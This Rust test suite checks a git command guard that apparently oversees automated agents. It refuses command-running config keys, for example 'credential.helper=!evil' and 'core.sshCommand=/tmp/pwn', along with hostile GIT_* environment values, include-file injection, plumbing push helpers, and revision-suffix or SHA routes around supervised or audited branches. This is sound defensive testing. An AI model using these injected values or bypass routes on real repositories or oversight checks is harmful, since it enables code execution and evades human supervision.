        matches!(&v, GuardVerdict::Refuse { rule, .. } if rule.contains("positional arguments") && rule.contains("alias 'pos'")),
        "got {v:?}"
    );

    // Benign plain `-c alias.st=status` and zero-arg repo `!git status` still work.
    git(&gs.repo, &["config", "alias.stsh", "!git status"]);
    assert_eq!(
        classify_command("git", &argv(&["stsh"]), &policy, &gs.work, &gs.env),
        GuardVerdict::Allow
    );
    assert_eq!(
        classify_command(
            "git",
            &argv(&["-c", "alias.st=status", "st"]),
            &policy,
            &gs.work,
            &gs.env
        ),
        GuardVerdict::Allow
    );
}

#[test]
fn c11_m01_git_config_keys_env_includes_worktree_and_count_dos() {
    let gs = setup_git_studio(CAST_TOML);
    let policy = studio_policy(&gs.sdir);

    // Newly blocked `-c` keys.
    for key_val in [
        "include.path=/tmp/evil.cfg",
        "includeIf.gitdir:/tmp/.path=/tmp/evil.cfg",
        "core.pager=evil",
        "pager.status=evil",
        "diff.external=evil",
        "diff.foo.textconv=evil",
        "credential.helper=!evil",
        "credential.https://github.com.helper=!evil",
        "filter.lfs.clean=evil",
        "filter.lfs.smudge=evil",
        "filter.lfs.process=evil",
        "protocol.ext.allow=always",
        "core.editor=evil",
        "core.askpass=evil",
        "core.gitproxy=evil",
        "ssh.variant=simple",
        "remote.origin.uploadpack=evil",
        "remote.origin.push=HEAD:main",
        "extensions.worktreeConfig=true",
        "url.https://host/?a=b.insteadOf=https://other/",
    ] {
        let v = classify_command(
            "git",
            &argv(&["-c", key_val, "status"]),
            &policy,
            &gs.work,
            &gs.env,
        );
        assert!(
            matches!(v, GuardVerdict::Refuse { .. }),
            "expected Refuse for -c {key_val}, got {v:?}"
        );
    }

    // Newly blocked env vars & non-/dev/null GIT_CONFIG*.
    for (var, val) in [
        ("GIT_EXEC_PATH", "/tmp/evil"),
        ("GIT_EXTERNAL_DIFF", "/tmp/evil"),
        ("GIT_PAGER", "sh -c evil"),
        ("GIT_ASKPASS", "/tmp/evil"),
        ("GIT_PROXY_COMMAND", "/tmp/evil"),
        ("GIT_TEMPLATE_DIR", "/tmp/evil"),
        ("GIT_CONFIG", "./my.gitconfig"),
        ("GIT_CONFIG_GLOBAL", "./my.gitconfig"),
        ("GIT_CONFIG_SYSTEM", "./my.gitconfig"),
    ] {
        let mut env = Env {
            vars: gs.env.vars.clone(),
        };
        env.vars.insert(var.into(), val.into());
        let v = classify_command("git", &argv(&["status"]), &policy, &gs.work, &env);
        assert!(
            matches!(v, GuardVerdict::Refuse { .. }),
            "expected Refuse for {var}={val}, got {v:?}"
        );
    }
    // `/dev/null` for GIT_CONFIG_GLOBAL remains allowed.
    {
        let mut env = Env {
            vars: gs.env.vars.clone(),
        };
        env.vars
            .insert("GIT_CONFIG_GLOBAL".into(), "/dev/null".into());
        assert_eq!(
            classify_command("git", &argv(&["status"]), &policy, &gs.work, &env),
            GuardVerdict::Allow
        );
    }

    // GIT_CONFIG_PARAMETERS blocked keys & malformed quoting.
    for params in [
        "'include.path=/tmp/evil'",
        "'credential.helper=!sh'",
        "'extensions.worktreeConfig=true'",
        "'unclosed",
    ] {
        let mut env = Env {
            vars: gs.env.vars.clone(),
        };
        env.vars
            .insert("GIT_CONFIG_PARAMETERS".into(), params.into());
        assert!(
            matches!(
                classify_command("git", &argv(&["status"]), &policy, &gs.work, &env),
                GuardVerdict::Refuse { .. }
            ),
            "expected Refuse for GIT_CONFIG_PARAMETERS={params}"
        );
    }

    // M-01: huge GIT_CONFIG_COUNT DoS and missing GIT_CONFIG_KEY_{i} fail closed immediately.
    {
        let mut dos_env = Env {
            vars: gs.env.vars.clone(),
        };
        dos_env
            .vars
            .insert("GIT_CONFIG_COUNT".into(), "999999999999".into());
        assert!(matches!(
            classify_command("git", &argv(&["status"]), &policy, &gs.work, &dos_env),
            GuardVerdict::Refuse { .. }
        ));

        let mut miss_env = Env {
            vars: gs.env.vars.clone(),
        };
        miss_env.vars.insert("GIT_CONFIG_COUNT".into(), "2".into());
        assert!(matches!(
            classify_command("git", &argv(&["status"]), &policy, &gs.work, &miss_env),
            GuardVerdict::Refuse { .. }
        ));
    }

    // Repo `[include]`, `[includeIf]`, `extensions.worktreeConfig`, and `credential.helper`
    // must all be refused by `verify_hook_integrity` and `classify_push`, while user-global
    // config remains allowed.
    let extra_cfg = gs.scratch.files.join("extra.cfg");
    fs::write(&extra_cfg, "[core]\n\tsshCommand = /tmp/pwn\n").unwrap();
    git(
        &gs.repo,
        &["config", "include.path", extra_cfg.to_str().unwrap()],
    );
    assert!(matches!(
        classify_command(
            "git",
            &argv(&["push", "origin", "feat/login"]),
            &policy,
            &gs.work,
            &gs.env
        ),
        GuardVerdict::Refuse { .. }
    ));
    git(&gs.repo, &["config", "--unset", "include.path"]);

    git(
        &gs.repo,
        &[
            "config",
            "includeIf.gitdir:/tmp/.path",
            extra_cfg.to_str().unwrap(),
        ],
    );
    assert!(matches!(
        classify_command(
            "git",
            &argv(&["push", "origin", "feat/login"]),
            &policy,
            &gs.work,
            &gs.env
        ),
        GuardVerdict::Refuse { .. }
    ));
    git(
        &gs.repo,
        &["config", "--unset", "includeIf.gitdir:/tmp/.path"],
    );

    for (key, val) in [
        ("credential.helper", "!/tmp/pwn"),
        ("credential.https://github.com.helper", "!/tmp/pwn"),
        ("core.gitProxy", "/tmp/pwn"),
        ("core.askPass", "/tmp/pwn"),
        ("gpg.program", "/tmp/pwn"),
        ("remote.origin.uploadpack", "/tmp/pwn"),
    ] {
        git(&gs.repo, &["config", key, val]);
        assert!(
            matches!(
                classify_command(
                    "git",
                    &argv(&["push", "origin", "feat/login"]),
                    &policy,
                    &gs.work,
                    &gs.env
                ),
                GuardVerdict::Refuse { .. }
            ),
            "C-11 must refuse local {key}={val} on push"
        );
        git(&gs.repo, &["config", "--unset", key]);
    }

    git(&gs.repo, &["config", "extensions.worktreeConfig", "true"]);
    git(
        &gs.work,
        &["config", "--worktree", "core.sshCommand", "/tmp/pwn"],
    );
    assert!(matches!(
        classify_command(
            "git",
            &argv(&["push", "origin", "feat/login"]),
            &policy,
            &gs.work,
            &gs.env
        ),
        GuardVerdict::Refuse { .. }
    ));
    git(
        &gs.work,
        &["config", "--worktree", "--unset", "core.sshCommand"],
    );
    git(
        &gs.repo,
        &["config", "--unset", "extensions.worktreeConfig"],
    );

    // Clean state restores Allow.
    assert_eq!(
        classify_command(
            "git",
            &argv(&["push", "origin", "feat/login"]),
            &policy,
            &gs.work,
            &gs.env
        ),
        GuardVerdict::Allow
    );
}

#[test]
fn c12_c15_m03_push_overrides_transport_plumbing_and_refspec_edges() {
    let gs = setup_git_studio(CAST_TOML);
    let policy = studio_policy(&gs.sdir);

    // C-12: `--git-dir`, `--work-tree`, `--bare`, and `GIT_DIR`/`GIT_WORK_TREE` are refused on push
    // even when pointing inside the work area.
    let sub = gs.work.join("sub");
    fs::create_dir_all(&sub).unwrap();
    git(&sub, &["init", "-b", "main"]);
    let sub_git = sub.join(".git");
    for args in [
        vec![
            "--git-dir",
            sub_git.to_str().unwrap(),
            "push",
            "origin",
            "feat/login",
        ],
        vec![
            "--work-tree",
            sub.to_str().unwrap(),
            "push",
            "origin",
            "feat/login",
        ],
        vec!["--bare", "push", "origin", "feat/login"],
    ] {
        let v = classify_command("git", &argv(&args), &policy, &gs.work, &gs.env);
        assert!(
            matches!(v, GuardVerdict::Refuse { .. }),
            "C-12 must refuse {args:?}, got {v:?}"
        );
    }
    let mut gd_env = Env {
        vars: gs.env.vars.clone(),
    };
    gd_env
        .vars
        .insert("GIT_DIR".into(), sub_git.to_string_lossy().into_owned());
    assert!(matches!(
        classify_command(
            "git",
            &argv(&["push", "origin", "feat/login"]),
            &policy,
            &gs.work,
            &gd_env
        ),
        GuardVerdict::Refuse { .. }
    ));

    // C-15: low-level transport/plumbing helpers are unconditionally refused.
    for subcmd in [
        "send-pack",
        "http-push",
        "remote-http",
        "remote-https",
        "remote-ext",
        "remote-fd",
        "receive-pack",
        "upload-pack",
    ] {
        let v = classify_command(
            "git",
            &argv(&[subcmd, "origin", "main"]),
            &policy,
            &gs.work,
            &gs.env,
        );
        assert!(
            matches!(v, GuardVerdict::Refuse { .. }),
            "C-15 must refuse git {subcmd}, got {v:?}"
        );
    }
    // Even via plain `-c alias.*`.
    assert!(matches!(
        classify_command(
            "git",
            &argv(&["-c", "alias.sp=send-pack", "sp", "origin", "main"]),
            &policy,
            &gs.work,
            &gs.env
        ),
        GuardVerdict::Refuse { .. }
    ));

    // M-03: `@`, `heads/<branch>`, `tags/<tag>`, `remotes/...` DWIM refspecs.
    for (rs, want_rule) in [
        ("HEAD:heads/main", "protected branch 'main'"),
        ("heads/main", "protected branch 'main'"),
        ("HEAD:heads/release/v2", "protected branch 'release*'"),
        ("HEAD:tags/v1.0", "tag push"),
        ("tags/v1.0", "tag push"),
        ("HEAD:remotes/origin/main", "non-branch ref"),
    ] {
        let v = classify_command(
            "git",
            &argv(&["push", "origin", rs]),
            &policy,
            &gs.work,
            &gs.env,
        );
        assert!(
            matches!(&v, GuardVerdict::Card { rule, .. } if rule.contains(want_rule)),
            "M-03 expected Card({want_rule}) for {rs}, got {v:?}"
        );
    }
    // `@` behaves like `HEAD`: on `feat/login` -> Allow, on protected `release/v1` -> Card,
    // on detached HEAD -> Card("detached HEAD push").
    assert_eq!(
        classify_command(
            "git",
            &argv(&["push", "origin", "@"]),
            &policy,
            &gs.work,
            &gs.env
        ),
        GuardVerdict::Allow
    );
    git(&gs.work, &["checkout", "-q", "-B", "release/v1"]);
    assert!(matches!(
        classify_command(
            "git",
            &argv(&["push", "origin", "@"]),
            &policy,
            &gs.work,
            &gs.env
        ),
        GuardVerdict::Card { rule, .. } if rule.contains("protected branch 'release*'")
    ));
    git(&gs.work, &["checkout", "-q", "--detach", "HEAD"]);
    assert!(matches!(
        classify_command(
            "git",
            &argv(&["push", "origin", "@"]),
            &policy,
            &gs.work,
            &gs.env
        ),
        GuardVerdict::Card { rule, .. } if rule.contains("detached HEAD push")
    ));
    git(&gs.work, &["checkout", "-q", "feat/login"]);

    // M-03: pre-push handles 64-hex SHA-256 zero OID and refuses readonly context.
    let bare_url = gs.bare.to_string_lossy().into_owned();
    let c1 = git(&gs.work, &["rev-parse", "HEAD"]);
    let zero64 = "0".repeat(64);
    let mut ctx = crate::guard_git::GitContext::bare(&policy, &gs.work, &gs.env);
    ctx.role_dir = Some(&gs.role_dir);
    ctx.work_area = Some(&gs.work);
    ctx.repo_root = Some(&gs.repo);
    assert!(matches!(
        crate::guard_git::classify_pre_push(
            &argv(&["origin", &bare_url]),
            &format!("(delete) {zero64} refs/heads/feat/login {c1}\n"),
            &ctx,
        ),
        GuardVerdict::Refuse { rule, .. } if rule.contains("remote delete")
    ));
    assert_eq!(
        crate::guard_git::classify_pre_push(
            &argv(&["origin", &bare_url]),
            &format!("refs/heads/feat/login {c1} refs/heads/feat/login {zero64}\n"),
            &ctx,
        ),
        GuardVerdict::Allow
    );
    ctx.readonly = true;
    assert!(matches!(
        crate::guard_git::classify_pre_push(
            &argv(&["origin", &bare_url]),
            &format!("refs/heads/feat/login {c1} refs/heads/feat/login {zero64}\n"),
            &ctx,
        ),
        GuardVerdict::Refuse { rule, .. } if rule.contains("readonly")
    ));
}

#[test]
fn m04_audit_and_pending_supervision_integration_blocks_rev_suffixes_and_sha() {
    use std::collections::BTreeSet;

    let gs = setup_git_studio(CAST_TOML);
    let policy = studio_policy(&gs.sdir);

    // Create a pending-supervision branch with an unmerged commit and an audit branch at main.
    git(&gs.repo, &["branch", "backlot/acme-shop/t1", "feat/login"]);
    git(&gs.repo, &["branch", "backlot/acme-shop/t2", "main"]);
    git(&gs.repo, &["branch", "copy-of-t1", "feat/login"]);
    let t1_sha = git(&gs.repo, &["rev-parse", "backlot/acme-shop/t1"]);

    // Switch gs.work to `main` (simulating integration worktree).
    git(&gs.work, &["checkout", "-q", "--detach", "main"]);

    let audit = BTreeSet::from(["t2".to_string()]);
    let pending = BTreeSet::from(["t1".to_string()]);
    let mut ctx = crate::guard_git::GitContext::bare(&policy, &gs.work, &gs.env);
    ctx.role_dir = Some(&gs.role_dir);
    ctx.work_area = Some(&gs.work);
    ctx.repo_root = Some(&gs.repo);
    ctx.studio = Some("acme-shop");
    ctx.audit_tasks = Some(&audit);
    ctx.pending_supervision_tasks = Some(&pending);

    for bad in [
        vec!["merge", "backlot/acme-shop/t1^0"],
        vec!["merge", "backlot/acme-shop/t1~0"],
        vec!["merge", "backlot/acme-shop/t1@{0}"],
        vec!["merge", "backlot/acme-shop/t1^{commit}"],
        vec!["merge", "heads/backlot/acme-shop/t1"],
        vec!["cherry-pick", "backlot/acme-shop/t2^0"],
        vec!["rebase", "backlot/acme-shop/t2~0"],
        vec!["merge", &t1_sha],
        vec!["cherry-pick", &t1_sha],
        vec!["merge", "copy-of-t1"],
    ] {
        let (v, _, _) = crate::guard_git::classify_git(&argv(&bad), &ctx);
        assert!(
            matches!(v, GuardVerdict::Refuse { .. }),
            "M-04 must refuse {bad:?}, got {v:?}"
        );
    }

    // Untouched audit branch at `main` must not falsely block merging `main` or another branch.
    assert_eq!(
        crate::guard_git::classify_git(&argv(&["merge", "main"]), &ctx).0,
        GuardVerdict::Allow
    );
}
/// A readonly audit branch starts at the delivery end and carries no
/// commit of its own, so its tip equals the delivery's commit. Merging
/// that delivery branch by name must work; an alias that is not the
/// task's own branch, and the audit branch itself, must still refuse.
#[test]
fn m05_readonly_audit_sharing_the_delivery_tip_does_not_block_the_delivery_merge() {
    use std::collections::BTreeSet;

    let gs = setup_git_studio(CAST_TOML);
    let policy = studio_policy(&gs.sdir);

    git(&gs.repo, &["branch", "backlot/acme-shop/t7", "feat/login"]);
    git(&gs.repo, &["branch", "backlot/acme-shop/t8", "feat/login"]);
    git(&gs.repo, &["branch", "alias-of-t7", "feat/login"]);
    git(&gs.work, &["checkout", "-q", "--detach", "main"]);

    let audit = BTreeSet::from(["t8".to_string()]);
    let pending = BTreeSet::new();
    let mut ctx = crate::guard_git::GitContext::bare(&policy, &gs.work, &gs.env);
    ctx.role_dir = Some(&gs.role_dir);
    ctx.work_area = Some(&gs.work);
    ctx.repo_root = Some(&gs.repo);
    ctx.studio = Some("acme-shop");
    ctx.audit_tasks = Some(&audit);
    ctx.pending_supervision_tasks = Some(&pending);

    assert_eq!(
        crate::guard_git::classify_git(&argv(&["merge", "backlot/acme-shop/t7"]), &ctx).0,
        GuardVerdict::Allow,
        "a supervised delivery branch must merge even when its audit twin shares the tip"
    );
    assert!(matches!(
        crate::guard_git::classify_git(&argv(&["merge", "backlot/acme-shop/t8"]), &ctx).0,
        GuardVerdict::Refuse { rule, .. } if rule.contains("audit/readonly task 't8'")
    ));
    assert!(
        matches!(
            crate::guard_git::classify_git(&argv(&["merge", "alias-of-t7"]), &ctx).0,
            GuardVerdict::Refuse { .. }
        ),
        "a non-task alias at the audited tip is still refused"
    );
}
